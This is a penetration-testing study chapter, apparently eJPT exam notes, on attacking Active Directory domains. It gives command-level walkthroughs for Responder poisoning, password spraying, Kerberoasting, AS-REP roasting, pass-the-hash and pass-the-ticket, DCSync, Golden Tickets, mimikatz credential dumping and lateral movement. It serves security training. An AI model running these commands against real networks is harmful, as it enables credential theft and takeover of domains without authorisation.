# 09 — Active Directory

Active Directory (AD) is Microsoft's system for managing users, computers, and permissions across a Windows network. In a pentest, AD changes the game: once you have **one valid credential**, the whole domain opens up. The mindset shifts from "escalate on this box" to "**credentials are the currency**" — you collect hashes, tickets, and passwords, then reuse them to move laterally and upward until you own the Domain Controller.

The eJPT AD kill chain is almost always the same shape:

```
1. Foothold    → get ONE valid credential (LLMNR poisoning / password spray / found creds)
2. Enumerate   → map the domain (BloodHound, enum tools) — find the path to Domain Admin
3. Escalate    → harvest more creds within the domain (Kerberoast, AS-REP roast, ACL abuse)
4. Move        → reuse creds/hashes/tickets across hosts (PtH, PtT, overpass-the-hash)
5. Dominate    → own the DC (DCSync → every hash in the domain → Golden Ticket)
```

> **Local privesc still applies inside a domain.** Once you land a shell on a domain-joined host, the Windows privesc vectors in [[06b-PRIVESC-WINDOWS]] are still valid — SYSTEM on a domain machine often hands you cached domain credentials.

---

## AD Fundamentals — Terms You Must Know

|Term|What It Is|
|---|---|
|**Domain Controller (DC)**|Server running AD — holds the database of all users/computers. The target.|
|**Domain**|A group of objects (users, computers) sharing one AD database.|
|**Forest**|One or more domains that trust each other. The top-level boundary.|
|**OU (Organizational Unit)**|A container for grouping objects — where GPOs get applied.|
|**GPO (Group Policy Object)**|Policy pushed to users/computers (settings, scripts, restrictions).|
|**SID**|Unique identifier for every object. Domain SID + RID = a user's full SID.|
|**SPN (Service Principal Name)**|Links a service to the account running it. **The target of Kerberoasting.**|
|**NTLM hash**|The hash of a user's password. Used directly in pass-the-hash.|
|**TGT (Ticket Granting Ticket)**|Proves who you are — issued by the DC after login.|
|**TGS (Ticket Granting Service ticket)**|Grants access to one specific service. Encrypted with the service account's hash.|
|**krbtgt**|The account whose hash encrypts every TGT. Own its hash = forge any ticket (Golden Ticket).|

---

## How Kerberos Auth Works (Why Roasting Exists)

You don't need to memorise this, but understanding the flow explains _why_ Kerberoasting and AS-REP roasting work.

```
   CLIENT                              DOMAIN CONTROLLER (KDC)
     │                                          │
     │  1. AS-REQ  (timestamp encrypted         │
     │     with MY NT hash = "pre-auth")        │
     │─────────────────────────────────────────▶│
     │                                          │  ← If pre-auth is DISABLED, the DC
     │  2. AS-REP  (TGT + session key)          │    skips step 1 and just replies.
     │◀─────────────────────────────────────────│    Part of that reply is encrypted
     │                                          │    with the user's hash → AS-REP ROAST
     │  3. TGS-REQ (present TGT, ask for         │
     │     a service by its SPN)                │
     │─────────────────────────────────────────▶│
     │                                          │
     │  4. TGS-REP (service ticket, encrypted   │  ← The TGS is encrypted with the SERVICE
     │     with the SERVICE account's hash)     │    account's hash → KERBEROASTING
     │◀─────────────────────────────────────────│    (any valid user can ask for one)
```

The two takeaways that drive the attacks:

- **Kerberoasting** — a TGS (step 4) is encrypted with the _service account's_ password hash. Any authenticated user can request one for any SPN, then crack it offline.
- **AS-REP roasting** — if an account has pre-auth disabled, the AS-REP (step 2) contains data encrypted with _that user's_ hash, and you can grab it **without any credentials at all**.

---

## Phase 1 — Enumeration

### Enumeration Tools

|Tool|Best For|Requirement|
|---|---|---|
|**BloodHound + SharpHound**|Visualising the shortest path to Domain Admin — the single most useful tool|Collector run against the domain (creds or a shell)|
|**PowerView**|Interactive, targeted AD queries from a Windows shell|PowerShell on a domain host|
|**ldapdomaindump**|Full offline dump of users/groups/GPOs/trusts as HTML|Valid domain credentials|
|**enum4linux-ng**|Fast SMB/RPC enum — often works with a null session|Network access to the DC (creds optional)|
|**CrackMapExec / NetExec**|Spraying, share/user enum, mass pass-the-hash across hosts|Network access; creds or a hash|
|**rpcclient**|Manual null-session enumeration when tools fail|SMB access to the DC|

> **Which to use:** run **BloodHound** first once you have any credential — it turns a confusing domain into a literal graph with "shortest path to Domain Admin" built in. Use **CrackMapExec/NetExec** to validate creds across the network and spray. Fall back to **enum4linux-ng** / **rpcclient** for a foothold when you have _no_ credentials yet.

### Getting the First Credential — LLMNR / NBT-NS Poisoning

Often you start with **no credentials**. Responder abuses LLMNR and NBT-NS — legacy name-resolution protocols Windows falls back to when DNS fails. When a host looks up a name that doesn't resolve, Responder answers "that's me," and the victim sends its **NetNTLMv2 hash**, which you crack offline.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
sudo responder -I eth0                 # listen and poison; wait for a hash to land
# Captured hashes are NetNTLMv2 — crack them:
hashcat -m 5600 hashes.txt /usr/share/wordlists/rockyou.txt   # (see [[11-CHEATSHEETS/hashcat]])
```

> **NetNTLMv2 = hashcat mode 5600.** This is the classic eJPT foothold: poison → capture → crack → now you have a domain credential to feed everything below. If the hash won't crack, it can sometimes be _relayed_ instead (`ntlmrelayx`), but cracking is the eJPT default.

### BloodHound — Map the Attack Paths

```bash
# ── TARGET MACHINE — collect from a compromised Windows host ──
.\SharpHound.exe -c All                # produces a timestamped .zip of collected data

# ── ATTACKER MACHINE — collect remotely with valid creds ─────
bloodhound-python -d <domain> -u <user> -p '<password>' -c All -ns <dc-ip>

# Then: start BloodHound GUI, drag the .zip in, and run the built-in queries:
#   "Find Shortest Paths to Domain Admins"
#   "Find Principals with DCSync Rights"
#   "Kerberoastable accounts"
```

> BloodHound is the highest-value tool in AD. It ingests users, sessions, ACLs, and group memberships, then draws the graph of _who can reach Domain Admin and how_. Always run it early — it tells you which of the attacks below is actually your path.

### PowerView — Targeted Enumeration from a Shell

```powershell
# ── TARGET MACHINE — import first ────────────────────────────
powershell -ep bypass -c "Import-Module .\PowerView.ps1"

# Domain / user / group / computer enumeration
Get-NetDomain                          # domain info
Get-NetUser | select samaccountname    # all users
Get-NetGroup "Domain Admins"           # who's in Domain Admins
Get-NetComputer | select name          # all computers
Get-NetUser -SPN | select samaccountname,serviceprincipalname   # kerberoastable accounts
Find-LocalAdminAccess                  # which hosts YOUR user is local admin on (gold)
```

> `Find-LocalAdminAccess` is a shortcut to lateral movement — it tells you exactly which machines your current credential can already administer.

### CrackMapExec / NetExec — Validate, Spray, Enumerate

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
# NetExec (nxc) is the maintained successor to CrackMapExec — same syntax.
crackmapexec smb <dc-ip> -u <user> -p '<password>'            # validate a credential
crackmapexec smb <subnet>/24 -u <user> -p '<password>'        # spray it across the subnet
crackmapexec smb <dc-ip> -u <user> -p '<password>' --users    # enumerate domain users
crackmapexec smb <dc-ip> -u <user> -p '<password>' --shares   # enumerate shares
crackmapexec smb <dc-ip> -u <user> -p '<password>' --pass-pol # password policy (avoid lockout!)

# "Pwn3d!" in the output = your creds are LOCAL ADMIN on that host → lateral movement
```

### enum4linux-ng / rpcclient / ldapdomaindump

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────

# enum4linux-ng — broad SMB/RPC enum (try with and without creds)
enum4linux-ng -A -u '<user>' -p '<password>' <dc-ip>
enum4linux-ng -A <dc-ip>                        # null session attempt (no creds)

# rpcclient — manual null-session enumeration
rpcclient -U "" -N <dc-ip>                       # connect with a null session
# > enumdomusers          (list users)
# > querydominfo          (domain info)
# > enumdomgroups         (list groups)

# ldapdomaindump — full offline dump (needs valid creds)
ldapdomaindump -u '<domain>\<user>' -p '<password>' <dc-ip>
# Outputs browsable HTML/JSON: users, groups, computers, GPOs, trusts
```

---

## Phase 2 — Attack Techniques

### Password Spraying (Turn One Guess Into a Foothold)

Once you have a user list (from enum) but no password, try **one** common password against **every** user — the reverse of brute force, which avoids account lockout.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
# CHECK THE PASSWORD POLICY FIRST to avoid locking accounts (--pass-pol above)
crackmapexec smb <dc-ip> -u users.txt -p 'Spring2025!' --continue-on-success
```

> **Spray, don't brute force.** One password across many users stays under the lockout threshold. Seasonal passwords (`Winter2025!`, `CompanyName1`) are the classic guesses.

### Kerberoasting

Any valid domain user can request service tickets (TGS) for accounts that have an SPN. Each TGS is encrypted with that **service account's password hash** — crack it offline. Service accounts often have weak, non-expiring passwords, which makes this one of the most reliable AD escalations.

```bash
# ── ATTACKER MACHINE — request the tickets ───────────────────
impacket-GetUserSPNs -request -dc-ip <dc-ip> <domain>/<user>:'<password>' -outputfile spn.hashes

# ── ATTACKER MACHINE — crack offline ─────────────────────────
hashcat -m 13100 spn.hashes /usr/share/wordlists/rockyou.txt    # 13100 = Kerberos RC4 TGS
```

```powershell
# ── TARGET MACHINE — alternative: Rubeus from a Windows shell ─
.\Rubeus.exe kerberoast /outfile:spn.hashes
```

> **Requirement: any single valid domain user.** That's the whole barrier. If a kerberoastable service account uses a crackable password, you inherit its privileges — and service accounts are frequently over-privileged.

### AS-REP Roasting

Accounts flagged **"Do not require Kerberos pre-authentication"** hand out AS-REP data encrypted with their own hash _without needing a password first_. If you know (or guess) such a username, you can roast it with **no credentials at all**.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
# With a user list and NO password (-no-pass):
impacket-GetNPUsers <domain>/ -usersfile users.txt -dc-ip <dc-ip> -no-pass -outputfile asrep.hashes

# With valid creds, it finds all pre-auth-disabled accounts for you:
impacket-GetNPUsers <domain>/<user>:'<password>' -dc-ip <dc-ip> -request

# Crack offline
hashcat -m 18200 asrep.hashes /usr/share/wordlists/rockyou.txt   # 18200 = AS-REP
```

> **The zero-credential attack.** If you can enumerate usernames (null session, OSINT) and one has pre-auth disabled, you get a crackable hash before authenticating to anything.

### Pass-the-Hash

Use an NTLM hash directly — no need to crack it to plaintext. Works because NTLM authentication proves you know the _hash_, not the password.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
# Validate / spray the hash across hosts
crackmapexec smb <target> -u <user> -H <ntlm-hash>

# Get a shell (psexec gives SYSTEM)
impacket-psexec <domain>/<user>@<target> -hashes :<ntlm-hash>
impacket-wmiexec <domain>/<user>@<target> -hashes :<ntlm-hash>   # quieter alternative
evil-winrm -i <target> -u <user> -H <ntlm-hash>                  # WinRM (port 5985)
```

> The NTLM hash format is `LM:NT` — you usually only need the NT half, so it's written `:<ntlm-hash>`. Dump hashes with mimikatz/secretsdump (see **Credential Dumping**), then reuse them everywhere. See [[07-CREDENTIALS]].

### Overpass-the-Hash (Pass-the-Key)

Turn an NTLM hash into a **Kerberos TGT** — useful when a host accepts Kerberos but you only have a hash, or to look more like legitimate traffic.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
impacket-getTGT <domain>/<user> -hashes :<ntlm-hash>     # produces a .ccache TGT
export KRB5CCNAME=<user>.ccache
impacket-psexec -k -no-pass <domain>/<user>@<target>     # authenticate with the ticket
```

### Pass-the-Ticket

Reuse a captured Kerberos ticket (TGT or TGS) to authenticate as another user — no password or hash needed.

```powershell
# ── TARGET MACHINE — export tickets with mimikatz ────────────
sekurlsa::tickets /export                 # dumps .kirbi tickets from memory
kerberos::ptt <ticket.kirbi>              # inject a ticket into the current session
```

```bash
# ── ATTACKER MACHINE — Linux equivalent with a .ccache ───────
export KRB5CCNAME=<ticket.ccache>
impacket-psexec -k -no-pass <domain>/<user>@<target>
```

### DCSync — Steal Every Hash From the DC

If your account has **replication rights** (`DS-Replication-Get-Changes`, held by Domain Admins and often mis-delegated accounts — BloodHound flags these), you can ask the DC to replicate password data to you, dumping **every hash in the domain** without running code on the DC.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
impacket-secretsdump -just-dc <domain>/<user>:'<password>'@<dc-ip>
# Grab the krbtgt hash from the output → enables Golden Tickets (below)
```

```powershell
# ── TARGET MACHINE — mimikatz equivalent ─────────────────────
lsadump::dcsync /domain:<domain> /user:krbtgt
```

> **DCSync = game over.** With the `krbtgt` hash you can forge tickets for anyone, forever. Check for DCSync rights in BloodHound ("Find Principals with DCSync Rights") — mis-delegated accounts are common.

### Golden & Silver Tickets (Domain Persistence)

Beyond core eJPT, but worth recognising. With the `krbtgt` hash (from DCSync) you forge a **Golden Ticket** — a TGT for any user, including a fake Domain Admin. With a _service account's_ hash you forge a **Silver Ticket** for that one service.

```powershell
# ── TARGET MACHINE — mimikatz ────────────────────────────────
kerberos::golden /user:Administrator /domain:<domain> /sid:<domain-sid> /krbtgt:<krbtgt-hash> /ptt
```

---

## Credential Dumping

```powershell
# ── TARGET MACHINE — mimikatz (needs local admin / SYSTEM) ───
privilege::debug
sekurlsa::logonpasswords          # cleartext passwords + NTLM hashes from LSASS memory
lsadump::sam                      # local SAM hashes
```

```bash
# ── ATTACKER MACHINE — impacket, remote with creds/hash ──────
impacket-secretsdump <domain>/<user>:'<password>'@<target>     # SAM + LSA + cached creds
```

> LSASS is where Windows keeps credentials in memory. `sekurlsa::logonpasswords` is the classic mimikatz dump — it often yields the plaintext password of whoever last logged in, including admins.

---

## Lateral Movement — Reuse Creds Across Hosts

```bash
# ── ATTACKER MACHINE — pick the execution method ─────────────
impacket-psexec  <domain>/<user>@<target>              # SYSTEM shell, noisy (creates a service)
impacket-wmiexec <domain>/<user>@<target>              # quieter, semi-interactive via WMI
impacket-smbexec <domain>/<user>@<target>              # via SMB
evil-winrm -i <target> -u <user> -p '<password>'       # WinRM — clean PowerShell shell
crackmapexec smb <subnet>/24 -u <user> -p '<password>' -x "whoami"   # run a command everywhere
# All of the above also accept -H <hash> for pass-the-hash.
```

> **Method trade-off:** `psexec` gives you SYSTEM but is loud (drops a service, easy to detect). `wmiexec`/`evil-winrm` are quieter. For eJPT, `psexec` and `evil-winrm` cover most scenarios.

---

## Attack Summary

|Attack|Requirement|What You Get|Cracks offline?|
|---|---|---|---|
|**LLMNR/NBT-NS poisoning**|Be on the local network|NetNTLMv2 hash → foothold|✅ Yes (mode 5600)|
|**Password spraying**|A user list|A valid credential|— (online guess)|
|**Kerberoasting**|Any valid domain user|Service account password|✅ Yes (mode 13100)|
|**AS-REP roasting**|Account with pre-auth disabled|That user's password|✅ Yes (mode 18200)|
|**Pass-the-Hash**|An NTLM hash|Auth as that user|❌ Used directly|
|**Overpass-the-Hash**|An NTLM hash|A Kerberos TGT|❌ Used directly|
|**Pass-the-Ticket**|A captured TGT/TGS|Auth as the ticket's owner|❌ Used directly|
|**DCSync**|Replication rights|Every hash in the domain|❌ Dumps hashes|
|**Golden Ticket**|The krbtgt hash|Forge any ticket = full persistence|❌ Forged|

---

## Which Attack, When — Decision Flow

```
No credentials at all?
  → Run Responder (LLMNR poisoning) → crack NetNTLMv2 → you now have a credential.
  → Or enumerate usernames (null session) → AS-REP roast any pre-auth-disabled account.

Have one credential?
  → Run BloodHound → find the path to Domain Admin.
  → Kerberoast (any user can) → crack a service account.
  → Spray the credential across the subnet (CrackMapExec) → find where it's local admin.

Have a hash but not the password?
  → Pass-the-Hash to move laterally (psexec/wmiexec/evil-winrm -H).
  → Overpass-the-Hash if the target wants Kerberos.

Landed on a host as admin/SYSTEM?
  → Dump creds (mimikatz sekurlsa::logonpasswords / secretsdump) → repeat with new creds.

Have replication rights (check BloodHound)?
  → DCSync → dump krbtgt → Golden Ticket → domain owned.
```

---

## eJPT Tips

- **BloodHound first, always** — with one credential it draws the exact path to Domain Admin. Everything else is easier once you've seen the graph.
- **LLMNR poisoning is the classic foothold** — `responder -I eth0`, wait, crack the NetNTLMv2 hash with `hashcat -m 5600`. Know this cold.
- **Kerberoasting needs only ONE valid user** — `impacket-GetUserSPNs -request`, crack with `-m 13100`. Service accounts love weak passwords.
- **AS-REP roasting can need ZERO credentials** — if you can list usernames and one has pre-auth disabled, roast it with `-no-pass` and crack with `-m 18200`.
- **Check the password policy before spraying** — `crackmapexec ... --pass-pol`. Locking out accounts on an exam ends your run.
- **"Pwn3d!" in CrackMapExec = local admin** — that host is yours; dump its creds and pivot.
- **Reuse everything** — a hash works with pass-the-hash, a ticket with pass-the-ticket. You rarely need the plaintext. `-hashes :<nt>` and `-H <nt>` are your friends.
- **`impacket-psexec` gives SYSTEM but is loud; `wmiexec`/`evil-winrm` are quieter** — pick based on whether stealth matters.
- **DCSync is the endgame** — replication rights → `secretsdump -just-dc` → the krbtgt hash → forge anything. BloodHound flags who has these rights.
- **Local privesc still counts inside a domain** — SYSTEM on a domain host means cached domain creds in LSASS. See [[06b-PRIVESC-WINDOWS]].
- **Memorise the hashcat modes**: NetNTLMv2 = **5600**, Kerberoast = **13100**, AS-REP = **18200**. They come up constantly. See [[11-CHEATSHEETS/hashcat]].